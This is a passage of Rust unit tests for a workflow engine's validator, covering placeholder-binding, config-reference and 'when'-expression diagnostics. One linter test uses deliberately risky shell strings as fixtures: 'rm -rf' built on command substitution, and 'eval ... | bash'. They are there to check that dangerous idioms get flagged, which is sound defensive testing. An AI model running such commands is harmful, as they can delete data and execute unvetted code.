            let mut config = WorkflowConfig::parse(toml).unwrap();
            let validate_count = validate_format(&config)
                .diagnostics
                .iter()
                .filter(|d| d.code == "E024")
                .count();
            config.expand_wildcards().unwrap();
            let plan = reserved_placeholder_findings(&config);
            (validate_count, plan.len())
        };

        // (a) envvars, bound by BOTH a group metadata column and a declared
        // table of the same name: neither can bind the namespaced form on
        // an envvars value.
        let envvars = r#"
            [workflow]
            name = "envvars-surface"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1"]
            metadata = { lane = "L1" }

            [[values]]
            name = "lane"
            values = ["L1"]

            [[rules]]
            name = "merge"
            input = ["raw/{lane}/{sample}.txt"]
            output = ["merged/{lane}/{sample}.txt"]
            envvars = { X = "{values.lane}" }
            shell = "echo $X > {output}"
        "#;
        let (validate, plan) = counts(envvars);
        assert_eq!(validate, 1, "envvars surface must be E024");
        assert_eq!(plan, 1, "the plan gate must agree with validate");
        // The bare spelling on envvars is the executor's supported form.
        let bare = envvars.replace("{values.lane}", "{lane}");
        assert_eq!(counts(&bare), (0, 0), "bare envvars tokens are not E024");

        // (b) string params: interpolated after placeholder resolution.
        let params = r#"
            [workflow]
            name = "params-surface"

            [[pairs]]
            pair_id = "P1"
            experiment = "S1"
            control = "S2"
            metadata = { lane = "L1" }

            [[rules]]
            name = "merge"
            input = ["raw/{pair_id}.txt"]
            output = ["merged/{pair_id}.txt"]
            params = { p = "{values.lane}" }
            shell = "echo {params.p} > {output}"
        "#;
        let (validate, plan) = counts(params);
        assert_eq!(validate, 1, "parameter surface must be E024");
        assert_eq!(plan, 1, "the plan gate must agree with validate");

        // (c) benchmark path.
        let benchmark = r#"
            [workflow]
            name = "benchmark-surface"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1"]
            metadata = { lane = "L1" }

            [[rules]]
            name = "merge"
            input = ["raw/{sample}.txt"]
            output = ["merged/{sample}.txt"]
            benchmark = "bench/{values.lane}.tsv"
            shell = "echo hi > {output}"
        "#;
        let (validate, plan) = counts(benchmark);
        assert_eq!(validate, 1, "benchmark surface must be E024");
        assert_eq!(plan, 1, "the plan gate must agree with validate");

        // (d) a truly unbound name on those surfaces fails the same way.
        let typo = benchmark.replace("{values.lane}", "{values.typo}");
        let (validate, plan) = counts(&typo);
        assert_eq!(validate, 1);
        assert_eq!(plan, 1);

        // (e) the two values-namespace sub-classes are distinguishable so
        // `validate --as-include` can skip only the parent-dependent one.
        let surface_finding = {
            let config = WorkflowConfig::parse(envvars).unwrap();
            let diagnostics = validate_format(&config).diagnostics;
            diagnostics
                .into_iter()
                .find(|d| d.code == "E024")
                .expect("envvars surface finding")
        };
        assert!(is_values_namespace_surface_diagnostic(&surface_finding));
        assert!(!is_values_namespace_placeholder_diagnostic(
            &surface_finding
        ));
        let binding_finding = {
            let config = WorkflowConfig::parse(
                r#"
                [workflow]
                name = "binding-only"

                [[rules]]
                name = "merge"
                input = ["raw/in.txt"]
                output = ["merged.txt"]
                shell = "echo {values.typo} > merged.txt"
                "#,
            )
            .unwrap();
            let diagnostics = validate_format(&config).diagnostics;
            diagnostics
                .into_iter()
                .find(|d| d.code == "E024")
                .expect("binding-class finding")
        };
        assert!(is_values_namespace_placeholder_diagnostic(&binding_finding));
        assert!(!is_values_namespace_surface_diagnostic(&binding_finding));
    }

    /// Issue #1477 final review: the scatter-variable subtraction must not
    /// fire when a PRE-scatter fan-out supplies the same name — a metadata
    /// column named like the scatter variable bakes the namespaced form
    /// before the scatter pass, so validate stays green and the value is
    /// baked into the scattered instance.
    #[test]
    fn e024_values_namespace_scatter_variable_keeps_a_pre_scatter_binding() {
        let toml = r#"
            [workflow]
            name = "scatter-metadata-binding"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1"]
            metadata = { chunk = "c1" }

            [[rules]]
            name = "split"
            input = ["raw/{sample}.txt"]
            output = ["merged_{sample}.txt"]
            shell = "echo {values.chunk} > {output}"

            [rules.scatter]
            variable = "chunk"
            values = ["a"]
        "#;
        let mut config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = validate_format(&config).diagnostics;
        assert!(
            diagnostics.iter().all(|d| d.code != "E024"),
            "a metadata column named like the scatter variable binds the namespaced form: \
             {diagnostics:?}"
        );
        config.expand_wildcards().unwrap();
        assert_eq!(
            reserved_placeholder_findings(&config),
            Vec::<String>::new(),
            "the plan gate must agree with validate"
        );
        let instance = config
            .get_rule("split_cohort_S1_a")
            .expect("the pre-scatter fan-out and scatter pass both ran");
        assert_eq!(
            instance.shell.as_deref(),
            Some("echo c1 > {output}"),
            "the metadata value must be baked before the scatter pass"
        );
        assert_eq!(instance.output.to_vec(), vec!["merged_S1.txt".to_string()]);
    }

    /// Issue #1477 re-review: a producer's `output_pattern` wildcard is
    /// bound only on that producer's actual consumers (the deferral model
    /// keys on a bare `{wildcard}` in the rule's consumer fields). A rule
    /// referencing only `{values.<wildcard>}` is never deferred, so the
    /// token is unbound and E024 fires; a real consumer stays green.
    #[test]
    fn e024_values_namespace_requires_a_real_output_pattern_consumer() {
        let non_consumer = r#"
            [workflow]
            name = "not-a-consumer"

            [[rules]]
            name = "discover"
            output_pattern = "asm/{assembler}/contigs.fa"
            shell = "echo discovering"

            [[rules]]
            name = "report"
            output = ["report.txt"]
            shell = "echo {values.assembler} > report.txt"
        "#;
        let config = WorkflowConfig::parse(non_consumer).unwrap();
        let diagnostics = validate_format(&config).diagnostics;
        let e024: Vec<_> = diagnostics.iter().filter(|d| d.code == "E024").collect();
        assert_eq!(e024.len(), 1, "{diagnostics:?}");
        assert_eq!(e024[0].rule.as_deref(), Some("report"));
        assert!(
            e024[0].message.contains("{values.assembler}"),
            "{:?}",
            e024[0]
        );

        let consumer = r#"
            [workflow]
            name = "real-consumer"

            [[rules]]
            name = "discover"
            output_pattern = "asm/{assembler}/contigs.fa"
            shell = "echo discovering"

            [[rules]]
            name = "annotate"
            input = ["asm/{assembler}/contigs.fa"]
            output = ["asm/{assembler}/annotated.fa"]
            shell = "echo {values.assembler} > {output}"
        "#;
        let config = WorkflowConfig::parse(consumer).unwrap();
        let diagnostics = validate_format(&config).diagnostics;
        assert!(
            diagnostics.iter().all(|d| d.code != "E024"),
            "a real consumer binds the producer's wildcard: {diagnostics:?}"
        );
    }

    /// Issue #1477 review: the combine shell is scanned too, so a typo
    /// referenced only there fails validate and the expanded plan gate.
    #[test]
    fn e024_undeclared_values_in_combine_shell_fails_every_gate() {
        let toml = r#"
            [workflow]
            name = "combine-typo"

            [[rules]]
            name = "merge"
            input = ["raw/in.txt"]
            output = ["merged.txt"]
            transform = { split = { by = "part", values = ["a"] }, map = "echo hi > {output}", combine = { shell = "echo {values.typo} > {output}" } }
        "#;
        let mut config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = validate_format(&config).diagnostics;
        let e024: Vec<_> = diagnostics.iter().filter(|d| d.code == "E024").collect();
        assert_eq!(e024.len(), 1, "{diagnostics:?}");
        assert!(e024[0].message.contains("{values.typo}"), "{:?}", e024[0]);
        assert!(is_values_namespace_placeholder_diagnostic(e024[0]));
        config.expand_wildcards().unwrap();
        let findings = reserved_placeholder_findings(&config);
        assert_eq!(findings.len(), 1, "{findings:?}");
        assert!(
            findings[0].contains("rule 'merge_combine'") && findings[0].contains("{values.typo}"),
            "{findings:?}"
        );
    }

    /// Issue #1470 review: the static E024 exemption must not out-approximate
    /// the runtime binding on a HETEROGENEOUS fan-out. `[[pairs]]` /
    /// `[[sample_groups]]` entries carry their own metadata, so a column
    /// declared on only some of them is unbound on the rest — validate/lint
    /// used to stay green (the union of every declared key) while dry-run/
    /// run rejected the instances that never receive it. A name is exempt
    /// only when EVERY combo the rule fans out over binds it.
    #[test]
    fn e024_heterogeneous_fanout_requires_every_combo_binding() {
        // (validate E024 count, expanded plan-gate finding count).
        let counts = |toml: &str| -> (usize, usize) {
            let mut config = WorkflowConfig::parse(toml).unwrap();
            let validate_count = validate_format(&config)
                .diagnostics
                .iter()
                .filter(|d| d.code == "E024")
                .count();
            config.expand_wildcards().unwrap();
            let plan_count = reserved_placeholder_findings(&config).len();
            (validate_count, plan_count)
        };

        // Heterogeneous [[pairs]]: only P1 declares `log`.
        let hetero_pairs = r#"
            [workflow]
            name = "hetero-pairs"

            [[pairs]]
            pair_id = "P1"
            experiment = "S1"
            control = "S2"
            metadata = { log = "pair-log-1" }

            [[pairs]]
            pair_id = "P2"
            experiment = "S3"
            control = "S4"

            [[rules]]
            name = "merge"
            input = ["raw/{pair_id}.txt"]
            output = ["merged/{pair_id}.txt"]
            transform = { split = { by = "part", values = ["a"] }, map = "echo {log} > {output}" }
        "#;
        assert_eq!(counts(hetero_pairs), (1, 1), "heterogeneous pairs");

        // Heterogeneous [[sample_groups]]: only cohort A declares `log`.
        let hetero_groups = r#"
            [workflow]
            name = "hetero-groups"

            [[sample_groups]]
            name = "cohort_a"
            samples = ["S1"]
            metadata = { log = "sample-log-1" }

            [[sample_groups]]
            name = "cohort_b"
            samples = ["S2"]

            [[rules]]
            name = "merge"
            input = ["raw/{sample}.txt"]
            output = ["merged/{sample}.txt"]
            transform = { split = { by = "part", values = ["a"] }, map = "echo {log} > {output}" }
        "#;
        assert_eq!(counts(hetero_groups), (1, 1), "heterogeneous groups");

        // Homogeneous stays exempt: every combo binds `log`.
        let homogeneous = r#"
            [workflow]
            name = "homogeneous"

            [[pairs]]
            pair_id = "P1"
            experiment = "S1"
            control = "S2"
            metadata = { log = "pair-log-1" }

            [[pairs]]
            pair_id = "P2"
            experiment = "S3"
            control = "S4"
            metadata = { log = "pair-log-2" }

            [[rules]]
            name = "merge"
            input = ["raw/{pair_id}.txt"]
            output = ["merged/{pair_id}.txt"]
            transform = { split = { by = "part", values = ["a"] }, map = "echo {log} > {output}" }
        "#;
        assert_eq!(counts(homogeneous), (0, 0), "homogeneous pairs");

        // The intersection is taken over the combos that actually
        // materialize: a per-rule `when` that keeps only P1 (the pair that
        // binds `log`) must not be reported, and one that keeps only P2
        // (the pair that does not) must be.
        let when_keeps_bound = r#"
            [workflow]
            name = "when-keeps-bound"

            [[pairs]]
            pair_id = "P1"
            experiment = "S1"
            control = "S2"
            metadata = { log = "pair-log-1" }

            [[pairs]]
            pair_id = "P2"
            experiment = "S3"
            control = "S4"

            [[rules]]
            name = "merge"
            input = ["raw/{pair_id}.txt"]
            output = ["merged/{pair_id}.txt"]
            when = "wildcard.pair_id == 'P1'"
            transform = { split = { by = "part", values = ["a"] }, map = "echo {log} > {output}" }
        "#;
        assert_eq!(counts(when_keeps_bound), (0, 0), "when keeps bound pair");
        let when_keeps_unbound = when_keeps_bound.replace("== 'P1'", "== 'P2'");
        assert_eq!(
            counts(&when_keeps_unbound),
            (1, 1),
            "when keeps the unbound pair"
        );
    }

    /// Issue #1463 review F2: a transform map shell becomes the executing
    /// instance shell, so the static gates must scan it (validate used to
    /// exit 0 while run/dry-run failed after expansion). `{chunks}` stays
    /// valid ONLY in the combine shell.
    #[test]
    fn e024_scans_transform_map_shell_but_allows_combine_chunks() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "merge"
            output = ["merged.txt"]
            transform = { split = { by = "part", values = ["a", "b"] }, map = "echo {input} 2> {log} > {output}", combine = { shell = "cat {chunks} > {output}" } }
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        let e024: Vec<&Diagnostic> = result
            .diagnostics
            .iter()
            .filter(|d| d.code == "E024")
            .collect();
        assert_eq!(e024.len(), 1, "{:?}", result.diagnostics);
        assert!(e024[0].message.contains("transform map shell"), "{e024:?}");
        assert!(e024[0].message.contains("{log}"), "{e024:?}");
        assert!(
            !e024[0].message.contains("chunks"),
            "the combine shell's `{{chunks}}` is legitimate: {e024:?}"
        );

        // `{chunks}` in the MAP shell is never injected.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "merge"
            output = ["merged.txt"]
            transform = { split = { by = "part", values = ["a", "b"] }, map = "cat {chunks} > {output}" }
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.diagnostics.iter().any(|d| {
                d.code == "E024"
                    && d.message.contains("transform map shell")
                    && d.message.contains("{chunks}")
            }),
            "{:?}",
            result.diagnostics
        );
    }

    /// Issue #1463 review F3: `{log[N]}` for N > 0 is never substituted even
    /// when `log =` is declared; the hint must not tell the user to declare
    /// what already exists.
    #[test]
    fn e024_flags_log_index_out_of_range_even_when_declared() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "probe"
            log = "logs/probe.log"
            output = ["probe.txt"]
            shell = "echo hi > probe.txt 2> {log[1]}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        let hit = result
            .diagnostics
            .iter()
            .find(|d| d.code == "E024")
            .expect("out-of-range {log[1]} must be flagged");
        let suggestion = hit.suggestion.as_deref().unwrap_or_default();
        assert!(suggestion.contains("use `{log}`"), "{suggestion}");
        assert!(
            !suggestion.contains("declare `log ="),
            "log is already declared: {suggestion}"
        );
    }

    /// Issue #1463 review F1: surfaces that are never placeholder-rendered
    /// (envvars values, referenced string parameters, output paths) cannot
    /// be fixed by declaring `log =`; they are flagged with a surface fix.
    #[test]
    fn e024_flags_reserved_tokens_on_never_rendered_surfaces() {
        // envvars value, even with log declared.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "probe"
            log = "logs/probe.log"
            envvars = { PATH_EXTRA = "{log}" }
            output = ["probe.txt"]
            shell = "echo hi > probe.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        let hit = result
            .diagnostics
            .iter()
            .find(|d| d.code == "E024")
            .expect("an envvars value is never placeholder-rendered");
        assert!(hit.message.contains("envvars value"), "{hit:?}");
        assert!(
            !hit.suggestion
                .as_deref()
                .unwrap_or_default()
                .contains("declare `log ="),
            "declaring log cannot fix an envvars value: {hit:?}"
        );

        // Output path, even with log declared.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "probe"
            log = "logs/probe.log"
            output = ["{log}.txt"]
            shell = "echo hi > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        let hit = result
            .diagnostics
            .iter()
            .find(|d| d.code == "E024")
            .expect("output paths never receive placeholder values");
        assert!(hit.message.contains("output path"), "{hit:?}");

        // A string parameter is flagged only when a rendered command
        // interpolates it.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "unreferenced"
            log = "logs/unreferenced.log"
            params = { label = "{log}" }
            output = ["out1.txt"]
            shell = "echo hi > out1.txt"

            [[rules]]
            name = "referenced"
            log = "logs/referenced.log"
            params = { label = "{log}" }
            output = ["out2.txt"]
            shell = "echo {params.label} > out2.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        let hits: Vec<&Diagnostic> = result
            .diagnostics
            .iter()
            .filter(|d| d.code == "E024")
            .collect();
        assert_eq!(hits.len(), 1, "{:?}", result.diagnostics);
        assert_eq!(hits[0].rule.as_deref(), Some("referenced"));
        assert!(hits[0].message.contains("parameter value"), "{hits:?}");
    }

    /// A bare reserved token in an output path is UNCONDITIONAL: the
    /// output-path gate rejects it even when `strict_placeholders` is
    /// disabled, so the plan-time gate must fail closed on it (unlike a
    /// command/envvars/parameter token, which the switch can soften).
    #[test]
    fn unconditional_e024_covers_output_paths_only() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "out"
            log = "logs/out.log"
            output = ["{log}.txt"]
            shell = "echo hi > out.txt"

            [[rules]]
            name = "cmd"
            log = "logs/cmd.log"
            output = ["cmd.txt"]
            shell = "echo hi > cmd.txt 2> {log}"

            [[rules]]
            name = "env"
            log = "logs/env.log"
            envvars = { X = "{log}" }
            output = ["env.txt"]
            shell = "echo hi > env.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let unconditional = unconditional_reserved_placeholder_findings(&config);
        assert_eq!(unconditional.len(), 1, "{unconditional:?}");
        assert!(
            unconditional[0].contains("rule 'out'"),
            "only the output-path token is unconditional: {unconditional:?}"
        );

        // `{log[1]}` is namespaced, so the output-path residual check is
        // gated by `strict_placeholders` — not unconditional.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "out"
            log = "logs/out.log"
            output = ["{log[1]}.txt"]
            shell = "echo hi > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        assert!(
            unconditional_reserved_placeholder_findings(&config).is_empty(),
            "a namespaced log token is softened by the escape hatch"
        );

        // Always-substituted command tokens (`{threads}`, `{input}`, …) are
        // engine-reserved too: in an output path the residual gate rejects
        // them unconditionally (delta review item 4), while their use in a
        // command remains legitimate.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "threads_out"
            output = ["{threads}.txt"]
            shell = "echo hi > out.txt"

            [[rules]]
            name = "threads_cmd"
            output = ["cmd.txt"]
            shell = "echo {threads} {effective_threads} > cmd.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let unconditional = unconditional_reserved_placeholder_findings(&config);
        assert_eq!(unconditional.len(), 1, "{unconditional:?}");
        assert!(
            unconditional[0].contains("rule 'threads_out'")
                && unconditional[0].contains("{threads}"),
            "only the output-path command token is unconditional: {unconditional:?}"
        );

        // Bare `{input}`/`{output}` are outside the scanner's namespaced
        // I/O vocabulary (it requires a selector), but the output-path gate
        // rejects them all the same — the static scan must see them
        // (issue #1463 second delta review item 2).
        for token in ["{input}", "{output}"] {
            let toml = format!(
                "[workflow]\nname = \"test\"\n\n[[rules]]\nname = \"bare_io\"\n\
                 input = [\"a.txt\"]\noutput = [\"{token}.txt\"]\nshell = \"true\"\n"
            );
            let config = WorkflowConfig::parse(&toml).unwrap();
            let unconditional = unconditional_reserved_placeholder_findings(&config);
            assert_eq!(unconditional.len(), 1, "{token}: {unconditional:?}");
            assert!(
                unconditional[0].contains("rule 'bare_io'") && unconditional[0].contains(token),
                "{token}: {unconditional:?}"
            );
        }
    }

    /// A log path referencing its own placeholder is a self-reference the
    /// renderer deliberately keeps literal — the static gate must flag it
    /// with the self-reference fix, not "declare log".
    #[test]
    fn e024_flags_a_self_referential_log_path() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "probe"
            log = "{log}.txt"
            output = ["probe.txt"]
            shell = "echo hi > probe.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        let hit = result
            .diagnostics
            .iter()
            .find(|d| d.code == "E024")
            .expect("a self-referential log path must be flagged");
        assert!(
            hit.suggestion
                .as_deref()
                .unwrap_or_default()
                .contains("cannot reference"),
            "{hit:?}"
        );
    }

    #[test]
    fn lint_when_unbound_wildcard_key_fires_w027() {
        // Issue #85: a `when` referencing `wildcard.<key>` that no pair/
        // group metadata or [[values]] table can bind now evaluates false
        // (the rule never runs) — the lint must say so instead of the
        // incident repeating silently.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "download_sra"
            output = ["raw/{sample}.fq"]
            when = "wildcard.input_type == 'srr'"
            shell = "echo hi"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w027: Vec<&Diagnostic> = diagnostics.iter().filter(|d| d.code == "W027").collect();
        assert_eq!(
            w027.len(),
            1,
            "one W027 for unbound 'input_type', got: {diagnostics:?}"
        );
        assert!(w027[0].message.contains("input_type"));
        assert_eq!(w027[0].severity, Severity::Warning);
        assert_eq!(w027[0].rule.as_deref(), Some("download_sra"));
    }

    #[test]
    fn lint_len_non_numeric_comparison_fires_w029() {
        // Issue #252: `len()` compares element counts; comparing against a
        // non-numeric literal is a silent always-false — warn.
        let toml = r#"
            [workflow]
            name = "test"

            [config]
            gene_sets = ["hallmark"]

            [[rules]]
            name = "enrich"
            input = ["sets.txt"]
            output = ["out.txt"]
            when = "len(config.gene_sets) > 'few'"
            shell = "echo hi"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        let w029: Vec<&Diagnostic> = result
            .diagnostics
            .iter()
            .filter(|d| d.code == "W029")
            .collect();
        assert_eq!(w029.len(), 1, "one W029, got: {:?}", result.diagnostics);
        assert!(w029[0].message.contains("gene_sets"));
        assert_eq!(w029[0].severity, Severity::Warning);

        // Numeric comparisons never flag.
        let ok_toml = toml.replace("len(config.gene_sets) > 'few'", "len(config.gene_sets) > 0");
        let ok = WorkflowConfig::parse(&ok_toml).unwrap();
        assert!(
            validate_format(&ok)
                .diagnostics
                .iter()
                .all(|d| d.code != "W029")
        );
    }

    #[test]
    fn lint_when_bindable_wildcard_keys_are_silent() {
        // Standard pair/group keys, declared metadata keys, and [[values]]
        // names are all bindable per instance — no W027.
        let toml = r#"
            [workflow]
            name = "test"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1"]
            metadata = { input_type = "srr" }

            [[pairs]]
            pair_id = "P1"
            experiment = "T1"
            control = "N1"
            metadata = { source = "sra" }

            [[values]]
            name = "assembler"
            values = ["spades"]

            [[rules]]
            name = "sra_download"
            input = ["raw/{sample}.fq"]
            output = ["out/{sample}.fq"]
            when = "wildcard.input_type == 'srr'"
            shell = "echo {input}"

            [[rules]]
            name = "pair_step"
            input = ["reads/{pair_id}.fq"]
            output = ["out/{pair_id}.bam"]
            when = "wildcard.control != '' && wildcard.source == 'sra'"
            shell = "echo {input}"

            [[rules]]
            name = "value_step"
            input = ["x_{assembler}.txt"]
            output = ["y_{assembler}.txt"]
            when = "wildcard.assembler == 'spades'"
            shell = "echo {input}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w027: Vec<&Diagnostic> = diagnostics.iter().filter(|d| d.code == "W027").collect();
        assert_eq!(
            w027.len(),
            0,
            "declared metadata and values keys must not fire W027: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_declared_sample_sources_are_silent() {
        // sample_pattern, sample groups, pairs, values tables, and engine
        // placeholders all keep the wildcard expandable — no W024.
        let toml = r#"
            [workflow]
            name = "test"

            [config]
            sample_pattern = "data/{sample}.txt"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1", "S2"]
            metadata = { batch = "A" }

            [[pairs]]
            pair_id = "P1"
            experiment = "T1"
            control = "N1"
            metadata = { lane = "L1" }

            [[values]]
            name = "assembler"
            values = ["spades", "megahit"]

            [[rules]]
            name = "gen"
            input = ["data/{sample}_{batch}.txt"]
            output = ["out_{sample}.txt"]
            shell = "echo {threads} {input} {output} {assembler} {experiment} {pair_id} {lane} > {log}"

            [[rules]]
            name = "split_gen"
            input = ["x_{assembler}.txt"]
            output = ["y_{assembler}.txt"]
            scatter = { variable = "assembler", values = ["spades", "megahit"] }
            shell = "echo {assembler}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W024"),
            "no W024 expected, got: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_underscore_split_variable_is_not_literal() {
        // Transform split variables (`_`-prefixed) are engine-managed —
        // never flagged as undeclared.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "map"
            output = ["chunk_{_part}.txt"]
            shell = "echo {_part}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(!diagnostics.iter().any(|d| d.code == "W024"));
    }

    #[test]
    fn undefined_config_refs_covers_all_surfaces() {
        // The shared E005 gate (issue #142 H1): shell, script, input,
        // output, and when must all flag an unknown `{config.*}` key.
        let toml = r#"
            [workflow]
            name = "test"

            [config]
            good = "yes"

            [[rules]]
            name = "gen"
            input = ["{config.ineed_input}.txt"]
            output = ["{config.ineed_output}.txt"]
            script = "scripts/{config.ineed_script}.sh"
            shell = "echo {config.ineed_shell}"
            when = "config.ineed_when"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let rule = config.rules[0].clone();
        let diags = undefined_config_refs(&rule, &config);
        let codes: Vec<&str> = diags.iter().map(|d| d.code.as_str()).collect();
        assert_eq!(codes, vec!["E005"; 5], "one E005 per surface: {diags:?}");
        let joined = diags
            .iter()
            .map(|d| d.message.as_str())
            .collect::<Vec<_>>()
            .join(" | ");
        for key in [
            "ineed_shell",
            "ineed_script",
            "ineed_input",
            "ineed_output",
            "ineed_when",
        ] {
            assert!(joined.contains(key), "missing {key}: {joined}");
        }
        for d in &diags {
            assert_eq!(d.rule.as_deref(), Some("gen"));
            assert!(d.suggestion.is_some());
        }
        // Defined keys never flag.
        let defined_toml = r#"
            [workflow]
            name = "test"

            [config]
            good = "yes"

            [[rules]]
            name = "gen"
            input = ["{config.good}.txt"]
            output = ["{config.good}_out.txt"]
            shell = "echo {config.good}"
            when = "config.good"
        "#;
        let defined = WorkflowConfig::parse(defined_toml).unwrap();
        assert!(undefined_config_refs(&defined.rules[0], &defined).is_empty());
    }

    #[test]
    fn lint_missing_log() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            shell = "echo hello"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w004 = diagnostics
            .iter()
            .find(|d| d.code == "W004")
            .expect("W004 expected for shell rule without log");
        // Re-tiered to Info by #375 D5: the engine captures stdout/stderr
        // into job records regardless of `log`, so this is advisory.
        assert_eq!(w004.severity, Severity::Info);
    }

    #[test]
    fn lint_w023_aggregated_per_command_source() {
        // #375 D5: one W023 per command source, not one per matching
        // pattern. This rule trips three idioms in each of two commands.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "noisy"
            output = ["out.txt"]
            shell = """
            v=$(echo 1) && old=$(echo 2); rm -rf staging/`basename $v`
            """
            pre_exec = "rm -rf tmp/$(pwd) && eval echo x | bash"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = validate_format(&config).diagnostics;
        let w023: Vec<_> = diagnostics.iter().filter(|d| d.code == "W023").collect();
        assert_eq!(
            w023.len(),
            2,
            "expected exactly one W023 per command source, got {w023:?}"
        );
        assert!(w023.iter().all(|d| d.severity == Severity::Warning));
        // Aggregated message names every matched idiom, not just the first.
        let shell_msg = w023
            .iter()
            .find(|d| d.message.starts_with("shell "))
            .expect("W023 for the shell command");
        assert!(shell_msg.message.contains("command substitution via $()"));
        assert!(
            shell_msg
                .message
                .contains("command substitution via backticks")
        );
        assert!(shell_msg.message.contains("recursive force removal"));
    }

    #[test]
    fn when_bare_identifier_flagged_e018() {
        // Issue #791: an unrecognized bare identifier falls through to the
        // evaluator's default-true fallback — the rule silently RUNS. The
        // shared gate must reject it at validate/lint time.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step"
            when = 'params_mode == 1'
            output = ["out.txt"]
            shell = "echo ran > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diags = undefined_config_refs(&config.rules[0].clone(), &config);
        let e018: Vec<_> = diags.iter().filter(|d| d.code == "E018").collect();
        assert_eq!(e018.len(), 1, "bare identifier must fire E018: {diags:?}");
        assert_eq!(e018[0].severity, Severity::Error);
        assert!(e018[0].message.contains("params_mode"));

        // Bare-identifier truthiness is equally fail-open.
        let toml_truthy = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step"
            when = "foo"
            output = ["out.txt"]
            shell = "echo ran > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml_truthy).unwrap();
        let diags = undefined_config_refs(&config.rules[0].clone(), &config);
        assert!(
            diags
                .iter()
                .any(|d| d.code == "E018" && d.message.contains("foo")),
            "bare truthiness must fire E018: {diags:?}"
        );
    }

    #[test]
    fn when_vocabulary_shapes_not_flagged_e018() {
        // Every documented `when` shape must stay clean.
        let toml = r#"
            [workflow]
            name = "test"

            [config]
            mode = "WGS"
            min_reads = 1000
            gene_sets = ["a", "b"]
            samples = ["S1"]

            [[rules]]
            name = "cmp"
            when = 'config.mode == "WGS" && len(config.gene_sets) > 0'
            output = ["a.txt"]
            shell = "touch a.txt"

            [[rules]]
            name = "truthy"
            when = "config.samples"
            output = ["b.txt"]
            shell = "touch b.txt"

            [[rules]]
            name = "fns"
            when = 'file_exists("panel.vcf.gz") && reads_count("{sample}/trim.fq") > config.min_reads'
            output = ["c.txt"]
            shell = "touch c.txt"

            [[rules]]
            name = "placeholders"
            when = "{sample} != ''"
            output = ["d.txt"]
            shell = "touch d.txt"

            [[rules]]
            name = "literals"
            when = "'S1' == 'S1'"
            output = ["e.txt"]
            shell = "touch e.txt"

            [[rules]]
            name = "bools"
            when = "true"
            output = ["f.txt"]
            shell = "touch f.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        for rule in &config.rules {
            let diags = undefined_config_refs(rule, &config);
            assert!(
                !diags.iter().any(|d| d.code == "E018"),
                "rule '{}' must be clean: {diags:?}",
                rule.name
            );
        }
    }

    #[test]
    fn when_unknown_function_head_flagged_e018() {
        // An unknown `name(` call is exactly as fail-open as a bare atom.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step"
            when = "metadata_mode('sample_sheet.tsv') == 'paired'"
            output = ["out.txt"]
            shell = "echo ran > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diags = undefined_config_refs(&config.rules[0].clone(), &config);
        let e018: Vec<_> = diags.iter().filter(|d| d.code == "E018").collect();
        assert_eq!(e018.len(), 1, "unknown fn head must fire E018: {diags:?}");
        assert!(e018[0].message.contains("metadata_mode"));
    }

    #[test]
    fn workflow_stats_basic() {
        let config = WorkflowConfig::parse(sample_workflow()).unwrap();
        let stats = workflow_stats(&config);
